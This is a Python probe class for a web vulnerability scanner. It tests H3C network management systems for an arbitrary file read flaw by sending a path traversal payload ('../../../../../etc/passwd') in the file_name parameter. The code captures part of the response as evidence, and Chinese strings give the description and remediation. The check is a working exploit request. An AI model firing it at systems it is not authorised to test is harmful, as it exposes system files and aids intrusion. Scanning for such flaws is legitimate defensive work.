import requests
from requests.exceptions import RequestException
from urllib3.exceptions import InsecureRequestWarning

from web_probe_base import BaseWebProbe, WebProbeContext, WebVulnResult

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)


class H3CFileReadProbe(BaseWebProbe):
    vuln_id = "H3C-NMS-file-read"
    name = "H3C NMS file_name 任意文件读取"
    severity = "high"

    def match(self, context: WebProbeContext) -> bool:
        return True

    def run(self, context: WebProbeContext) -> list[WebVulnResult]:
        base_url = context.target.url
        if not base_url.startswith(("http://", "https://")):
            base_url = f"http://{base_url}"

        attack_url = base_url.rstrip("/") + "/webui/?file_name=../../../../../etc/passwd&g=sys_dia_data_down"
        try:
            resp = requests.get(attack_url, timeout=10, verify=False)
        except RequestException:
            return []

        if resp.status_code == 200 and "root" in resp.text:
            return [
                WebVulnResult(
                    vuln_id=self.vuln_id,
                    name=self.name,
                    severity=self.severity,
                    url=attack_url,
                    param="file_name",
                    description="H3C 网络管理系统 file_name 参数未限制，攻击者可读取任意系统文件。",
                    payload="../../../../../etc/passwd",
                    request_raw=f"GET {attack_url}",
                    response_raw=resp.text[:400],
                    remediation="升级设备版本，并在 Web 服务器层面对 file_name 参数进行路径校验。",
                )
            ]
        return []

